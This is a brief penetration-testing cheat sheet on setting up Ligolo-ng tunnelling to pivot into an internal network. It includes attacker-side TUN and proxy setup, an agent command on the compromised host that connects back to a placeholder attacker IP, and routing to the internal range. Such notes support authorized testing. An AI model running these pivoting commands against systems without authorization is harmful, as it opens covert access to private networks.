# Ligolo-ng

Back to [Forwarding](README.md)

Ligolo-ng creates a TUN interface for pivoting without a SOCKS proxy.

## Attacker Host

```bash
sudo ip tuntap add user <USERNAME> mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert
```

## Pivot Host

```bash
./agent -connect <ATTACKER_IP>:11601 -ignore-cert
```

## Proxy Console

```text
session
ifconfig
start
```

Add a route for the internal network when required:

```bash
sudo ip route add <INTERNAL_CIDR> dev ligolo
```

Remove the interface and routes during cleanup.
